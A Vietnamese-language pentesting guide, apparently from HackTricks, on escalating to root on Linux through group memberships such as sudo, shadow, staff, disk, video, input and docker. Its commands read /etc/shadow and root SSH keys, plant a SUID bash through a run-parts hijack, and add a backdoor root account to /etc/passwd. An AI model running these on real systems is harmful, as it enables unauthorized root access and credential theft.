# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Các nhóm đáng chú ý - Leo thang đặc quyền Linux

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Nhóm sudo/Quản trị viên

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Phương pháp 1**

**Đôi khi**, chính sách **/etc/sudoers** của hệ thống (hoặc một tệp được đưa vào từ đó) có các mục như sau:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Điều này có nghĩa là bất kỳ người dùng nào khớp với một trong hai mục đều có thể chạy mọi lệnh với tư cách bất kỳ người dùng đích nào thông qua `sudo` (tùy thuộc vào phần còn lại của chính sách).<sup>[[3]](#references)</sup>

Nếu đúng như vậy, để **trở thành root, bạn chỉ cần thực thi**:

```
sudo su
```

Nếu `sudo -l` cho phép gọi `adduser` với các giới hạn, chỉ kèm tên người dùng, hãy kiểm tra xem lệnh này có tạo nhóm chính cùng tên chưa tồn tại hay không. Một tài khoản mới trong nhóm đó có thể có thêm đặc quyền nếu chính sách sudoers có hiệu lực đã cấp các đặc quyền đó cho `%group`; hãy xác minh cả hành vi tạo nhóm lẫn quy tắc nhóm trước khi xem đây là một đường leo thang đặc quyền. Tạo tài khoản sẽ làm thay đổi hệ thống, vì vậy hãy kiểm tra chính sách trước.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Phương pháp 2

Tìm tất cả các tệp nhị phân SUID và kiểm tra xem có tệp nhị phân **Pkexec** hay không:

```bash
find / -perm -4000 2>/dev/null
```

Nếu **pkexec là một tệp nhị phân SUID**, nó chỉ có thể thực thi chương trình với tư cách người dùng khác khi polkit cho phép hành động được yêu cầu; riêng bit SUID không đảm bảo quyền root. Hãy kiểm tra chính sách đã cài đặt và quyền hạn của phiên đích, thay vì cho rằng chỉ cần thuộc nhóm **sudo** hoặc **admin** là đủ.<sup>[[4]](#references)[[5]](#references)</sup>

Với hướng khai thác riêng [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), trước tiên hãy xác minh rằng `pkexec` là tệp thực thi **do root sở hữu và có SUID** . Tệp nhị phân đã cài đặt nhưng không có bit đó không phải là lỗ hổng leo thang đặc quyền SUID cục bộ được mô tả trong khuyến cáo. Chuỗi phiên bản upstream chỉ là một manh mối: các bản phân phối có thể [chuyển bản sửa lỗi ngược về các phiên bản gói cũ hơn](https://ubuntu.com/security/CVE-2021-4034), vì vậy hãy kiểm tra gói của nhà cung cấp đã cài đặt và các biện pháp giảm thiểu trước khi kết luận hệ thống có lỗ hổng.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) là một hướng tấn công polkit khác: lỗi chạy đua trong phân quyền D-Bus, không phải lỗi SUID của `pkexec`. Hãy xem xét gói polkit của nhà cung cấp đã cài đặt và liệu có hành động D-Bus đặc quyền nào có thể truy cập được để thực hiện thay đổi hữu ích hay không; hướng tạo tài khoản cũng cần một dịch vụ phù hợp như AccountsService, và quyền sudo của nhóm mới phụ thuộc vào chính sách sudo có hiệu lực. Chỉ riêng phiên bản polkit được báo cáo hoặc dịch vụ đã cài đặt cũng chỉ là dấu hiệu ban đầu, đặc biệt khi nhà cung cấp [chuyển bản sửa lỗi ngược](https://access.redhat.com/security/cve/cve-2021-3560). Việc liệt kê thụ động không nên kích hoạt lỗi chạy đua.

Trên các bản phân phối vẫn sử dụng backend Local Authority cũ, hãy kiểm tra quy tắc nhóm của backend này bằng lệnh:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Tên nhóm và giá trị mặc định liên quan khác nhau tùy bản phân phối; nhóm chỉ hữu ích trong trường hợp này nếu chính sách cục bộ chỉ định nhóm đó.<sup>[[5]](#references)</sup>

Để **trở thành root, bạn có thể thực thi**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Nếu bạn thử thực thi **pkexec** và gặp **lỗi** này:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

Trong phiên SSH không có tác nhân xác thực nào được đăng ký, `pkexec` có thể báo lỗi này ngay cả khi chính sách cho phép hành động đó; tài liệu polkit mô tả `pkttyagent` là tác nhân xác thực dạng văn bản dành cho các phiên không dùng giao diện máy tính để bàn. Hành vi chính xác phụ thuộc vào phiên bản và bản phân phối, vì vậy hãy xác minh chính sách và cấu hình tác nhân tại máy. Một cách khắc phục được báo cáo cho các phiên bản NixOS bị ảnh hưởng là dùng **2 phiên SSH khác nhau**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

ACL từ chối quyền truy cập `su` đối với một tài khoản chỉ điều chỉnh quyền dùng tệp thực thi đó, chứ không áp dụng cho mọi con đường dẫn đến một hành động được quản trị viên cho phép. Nếu thông tin xác thực của quản trị viên bị lộ độc lập, hãy kiểm tra xem chính sách polkit có hiệu lực có cho phép một hành động riêng biệt, chẳng hạn như khởi chạy dịch vụ hệ thống tạm thời bằng `systemd-run`, không, tác nhân xác thực chấp nhận danh tính nào, và dịch vụ được tạo sẽ chạy dưới danh tính nào. [Polkit phân biệt việc xác thực với tư cách chủ sở hữu phiên và với tư cách quản trị viên](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), trong khi [systemd-run có thể yêu cầu trình quản lý hệ thống tạo một dịch vụ tạm thời](https://systemd.io/CONTROL_GROUP_INTERFACE/). Một mục trong lịch sử, lệnh đã cài đặt hoặc tệp chính sách có thể đọc được tự nó không chứng minh rằng hành động được cho phép hay thông tin xác thực hợp lệ; việc xem xét thụ động không nên gửi thông tin xác thực hoặc khởi chạy một unit.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Nhóm Wheel

Đôi khi, chính sách sudoers cũng có thể chứa mục này:

```
%wheel	ALL=(ALL:ALL) ALL
```

Điều này có nghĩa là bất kỳ người dùng nào khớp với mục này đều có thể chạy mọi lệnh với tư cách bất kỳ người dùng đích nào thông qua `sudo` (tùy thuộc vào các phần còn lại của chính sách).<sup>[[3]](#references)</sup>

Nếu đúng như vậy, để **trở thành root, bạn chỉ cần thực thi**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Nhóm Shadow

Trên các hệ thống có quyền cho phép, người dùng thuộc nhóm **shadow** có thể **đọc** **/etc/shadow**; hãy xác minh quyền truy cập và ACL thực tế trên mục tiêu:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Vì vậy, hãy đọc tệp và thử **bẻ khóa một số mã băm**.

Lưu ý nhanh về trạng thái khóa khi phân loại mã băm:
- Các mục có `!` hoặc `*` nhìn chung không thể dùng để đăng nhập bằng mật khẩu tương tác.
- `!hash` có nghĩa là mật khẩu đã bị khóa; các ký tự còn lại biểu thị trường mật khẩu trước khi bị khóa.
- Trường chứa `*` không phải là mã băm `crypt(3)` hợp lệ và ngăn đăng nhập bằng mật khẩu UNIX; không suy luận từ đó rằng trước đây mật khẩu đã từng được đặt.
Điều này hữu ích khi phân loại tài khoản ngay cả khi đăng nhập trực tiếp bị chặn.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Nhóm Staff

**staff**: Cho phép người dùng thêm các thay đổi cục bộ vào hệ thống (`/usr/local`) mà không cần quyền root (lưu ý rằng các tệp thực thi trong `/usr/local/bin` nằm trong biến PATH của mọi người dùng và có thể "ghi đè" các tệp thực thi cùng tên trong `/bin` và `/usr/bin`). So sánh với nhóm "adm", nhóm này liên quan nhiều hơn đến việc giám sát/bảo mật.<sup>[[2]](#references)[[7]](#references)</sup>

Trên các cấu hình Debian mà `/usr/local/bin` đứng trước `/usr/bin` trong `PATH` (như trong các ví dụ bên dưới), lệnh không ghi rõ đường dẫn sẽ được phân giải thành bản sao trong `/usr/local/bin` trước; hãy xác nhận `PATH` thực tế trên mục tiêu.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Nếu một tiến trình có đặc quyền phân giải lệnh không ghi rõ đường dẫn thông qua thư mục `/usr/local/bin` có thể ghi, việc thay thế lệnh đó có thể khiến lệnh chạy với các đặc quyền của tiến trình; hãy xác nhận đường dẫn thực tế và điều kiện kích hoạt trước khi kiểm thử.

Trên các hệ thống Ubuntu, `pam_motd` chạy các tập lệnh thực thi bằng `run-parts --lsbsysinit` với quyền root khi đăng nhập; các tác vụ cron cũng có thể dùng `run-parts`, nhưng điều này phụ thuộc vào bản phân phối và cấu hình.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Khi đăng nhập SSH mới, `pspy` có thể giúp xác nhận liệu đường dẫn này có thực sự được gọi trên máy đích hay không; công cụ này có thể quan sát dòng lệnh của tiến trình mà không cần quyền root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Khai thác**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Nhóm Disk

Tư cách thành viên nhóm **disk** có thể cấp quyền truy cập thô vào các thiết bị khối và thường **gần tương đương quyền root**; Debian mô tả quyền này là phần lớn tương đương root, nhưng hãy xác minh quyền thực tế của thiết bị và bố cục lưu trữ trên máy đích.<sup>[[7]](#references)</sup>

Các đường dẫn thiết bị thường gặp gồm `/dev/sd*`, nhưng NVMe và các bố cục lưu trữ khác sử dụng tên khác.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` hoạt động trên các hệ thống tệp ext2/ext3/ext4; những đường dẫn như `/root` và `/etc/shadow` ở trên là các tệp bên trong hệ thống tệp đã mở, còn đối số thứ hai của `dump` là đường dẫn đầu ra trên hệ thống tệp gốc.<sup>[[8]](#references)</sup> Ví dụ, lệnh này trích xuất `/tmp/asd1.txt` từ hệ thống tệp đã mở sang `/tmp/asd2.txt` trên hệ thống tệp gốc:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Tùy chọn `-w` mở hệ thống tệp ở chế độ đọc-ghi, còn lệnh `write` sao chép một tệp gốc vào hệ thống tệp đã mở. Tránh dùng tùy chọn này trên hệ thống tệp đang được gắn kết và hoạt động, vì các chỉnh sửa trực tiếp có thể làm hỏng hệ thống tệp; nếu có thể, hãy thao tác trên ảnh ngoại tuyến.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Nhóm Video

Dùng lệnh `w`, bạn có thể tìm **ai đang đăng nhập vào hệ thống** ; lệnh sẽ hiển thị kết quả tương tự như sau.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Mục **tty1** xác định bảng điều khiển ảo Linux đầu tiên; riêng mục này không chứng minh rằng có người dùng đang hiện diện trực tiếp tại máy, đặc biệt trong các vùng chứa hoặc môi trường khác.<sup>[[21]](#references)</sup>

Trên các hệ thống cung cấp thiết bị framebuffer có thể đọc được, tư cách thành viên nhóm **video** có thể cấp quyền truy cập vào thiết bị đó. Giao diện framebuffer của Linux mô tả `/dev/fb0` là thiết bị bộ nhớ có thể đọc, có thể sao chép để chụp ảnh màn hình; đường dẫn `/sys/class/graphics/fb0/virtual_size` chỉ khả dụng khi có thuộc tính fbdev sysfs này, vì vậy hãy kiểm tra máy đích trước.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Nếu phiên bản **GIMP** đã cài đặt có trình nhập dữ liệu thô, hãy mở **`screen.raw`** bằng trình nhập đó; khả năng hỗ trợ và các điều khiển sẽ khác nhau tùy phiên bản và phần bổ trợ.<sup>[[22]](#references)</sup>

![Nhóm Disk - Nhóm Video: Để mở ảnh thô, bạn có thể dùng GIMP, chọn tệp screen.raw và chọn loại tệp Dữ liệu ảnh thô](<../../../images/image (463).png>)

Đặt Width và Height của ảnh cho khớp với kích thước framebuffer; thử các định dạng pixel/Loại ảnh hiện có cho đến khi đầu ra dễ đọc.<sup>[[9]](#references)</sup>

![Nhóm Disk - Nhóm Video: Sau đó chỉnh Width và Height cho khớp với kích thước màn hình, rồi thử các Loại ảnh khác nhau (và chọn loại hiển thị màn hình rõ nhất)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Nhóm Input

Trên các hệ thống cấp cho nhóm `input` quyền đọc các thiết bị sự kiện bàn phím, thành viên nhóm có thể theo dõi các lần nhấn phím thô từ thiết bị đó. Trước tiên hãy kiểm tra quyền truy cập và ACL thực tế: một phiên đăng nhập cục bộ đang hoạt động có thể được cấp quyền thông qua ACL `uaccess`, và chỉ riêng tên nhóm không đảm bảo có quyền truy cập.<sup>[[23]](#references)[[24]](#references)</sup>

Tìm trình xử lý `eventX` của bàn phím, xác nhận tài khoản hiện tại có thể đọc nút thiết bị đó, rồi theo dõi một thử nghiệm ngắn được cho phép bằng `evtest`. **Không** dùng `--grab`: tùy chọn này chiếm quyền truy cập độc quyền và có thể khiến các ứng dụng khác không nhận được dữ liệu nhập.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` báo cáo mã phím chứ không phải văn bản hoàn chỉnh: giá trị `1` là nhấn, `0` là nhả và `2` là lặp lại. Điều này có thể làm lộ các phím được gõ trong một phiên khác bằng cùng bàn phím vật lý, bao gồm cả thông tin xác thực, nhưng bản thân nó không cấp quyền root. Trình quản lý tổng hợp cửa sổ trên máy tính không thu hồi quyền truy cập vào nút thiết bị thô.<sup>[[25]](#references)</sup>

Để xem các bước kiểm tra danh tính và phiên rộng hơn, hãy xem [người dùng và phiên](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Nhóm root

Việc là thành viên nhóm **root** không cấp UID của root, nhưng các tệp cho phép ghi theo nhóm và thuộc sở hữu của `root` vẫn có thể đáng chú ý khi dịch vụ hoặc thư viện có đặc quyền sử dụng chúng. Hãy xác minh quyền thực tế của tệp và cách tệp được dùng trước khi xem đây là một đường leo thang đặc quyền.

**Kiểm tra những tệp nào thành viên nhóm root có thể sửa đổi**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Nhóm Docker

Trên các bản cài đặt Docker chạy bằng root tiêu chuẩn, thành viên nhóm `docker` được cấp quyền truy cập cấp root vào trình nền Docker. Vì các bind mount mặc định có quyền đọc-ghi, người có thể kiểm soát trình nền đó có thể gắn `/` của máy chủ vào một vùng chứa rồi sửa đổi các tệp trên máy chủ; về cơ bản, việc này cấp quyền root trên máy chủ.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Tư cách thành viên nhóm có thể không đồng bộ giữa `/etc/group`, `/etc/gshadow` và mã thông báo của tiến trình hiện tại. Nếu người dùng không có trong `id -nG` nhưng `newgrp docker` chạy thành công, hãy kiểm tra nhóm hiển thị bằng `id` trong shell mới và thử xem socket Docker có thực sự ghi được hay không, cũng như nó có phục vụ trình nền chạy bằng root hay không. Chỉ riêng tên nhóm không chứng minh được quyền kiểm soát máy chủ. Hãy giới hạn thời gian cho phép thử `newgrp` tự động để lời nhắc nhập mật khẩu không làm đình trệ quá trình liệt kê.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Cuối cùng, nếu bạn không thích bất kỳ gợi ý nào ở trên, hoặc vì lý do nào đó chúng không hoạt động (tường lửa Docker API?), bạn luôn có thể thử **chạy một vùng chứa có đặc quyền rồi thoát ra khỏi vùng chứa đó** như được giải thích ở đây:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Nếu bạn có quyền ghi vào socket Docker, hãy đọc [**bài viết này về cách leo thang đặc quyền bằng cách lợi dụng socket Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Nhóm lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Nhóm adm

Thông thường, **thành viên** của nhóm **`adm`** có quyền **đọc các tệp nhật ký** nằm trong _/var/log/_.\
Vì vậy, nếu bạn đã xâm nhập được vào một người dùng thuộc nhóm này, nhất định hãy **xem các nhật ký**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Nhóm backup / operator / lp / mail

Các nhóm này có ý nghĩa khác nhau tùy dịch vụ và bản phân phối. Debian mô tả `backup` là nhóm được ủy quyền sao lưu/khôi phục, `lp` dành cho trình nền máy in và `mail` dành cho `/var/mail`; vì vậy hãy kiểm tra quyền cục bộ trước khi xem tư cách thành viên là một đường leo thang đặc quyền.<sup>[[7]](#references)</sup>

Chúng thường là phương tiện **tìm kiếm thông tin xác thực** hơn là con đường trực tiếp để có quyền root:
- **backup**: có thể làm lộ các bản lưu trữ chứa cấu hình, khóa, bản sao kết xuất cơ sở dữ liệu hoặc mã thông báo.
- **operator**: quyền truy cập vận hành đặc thù nền tảng có thể làm lộ dữ liệu nhạy cảm trong thời gian chạy.
- **lp**: hàng đợi/lưu trữ bản in có thể chứa nội dung tài liệu.
- **mail**: vùng lưu trữ thư có thể làm lộ liên kết đặt lại, mã OTP và thông tin xác thực nội bộ.

Hãy xem việc thuộc nhóm này là một phát hiện rò rỉ dữ liệu có mức độ nghiêm trọng cao và kiểm tra khả năng dùng lại mật khẩu/token.

## <span class="translation-source-anchor" id="auth-group"></span>Nhóm auth

Trên OpenBSD, khi S/Key được cấu hình, `/etc/skey` thuộc sở hữu của `root:auth` và cần thuộc nhóm `auth` mới truy cập được các bản ghi; Các bản ghi YubiKey được lưu trong `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Cấu hình OpenBSD 6.6 dễ bị tấn công khi bật S/Key hoặc YubiKey cho phép người dùng cục bộ có đặc quyền `auth` trở thành root; Qualys mô tả điều kiện tiên quyết và chuỗi khai thác, còn PoC được liên kết triển khai cách thức đó.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Xác thực pkexec/pkttyagent không cần phiên GUI (sự cố #18012 của NixOS)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups - Wiki Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Trang hướng dẫn Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — Tài liệu tham khảo polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — Tài liệu tham khảo polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Trang hướng dẫn Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Sổ tay bảo mật Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Trang hướng dẫn Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Thiết bị bộ đệm khung hình — Tài liệu nhân Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Trang hướng dẫn Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Trang hướng dẫn Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — Theo dõi tiến trình Linux mà không cần đặc quyền](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Quản lý Docker với tư cách người dùng không phải root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Chạy container — Tài liệu Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — Trang hướng dẫn OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — Trang hướng dẫn OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Lỗ hổng xác thực trong OpenBSD — Thông báo bảo mật của Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC khai thác cục bộ](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Trang hướng dẫn Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Các thiết bị được cấp phát trong Linux (phiên bản 4.x trở lên)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Nhập và xuất hình ảnh — Tài liệu GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Hướng dẫn về quyền truy cập thiết bị beep — Debian Sources](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — Sổ tay systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Mã sự kiện đầu vào — Tài liệu nhân Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Trang hướng dẫn Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
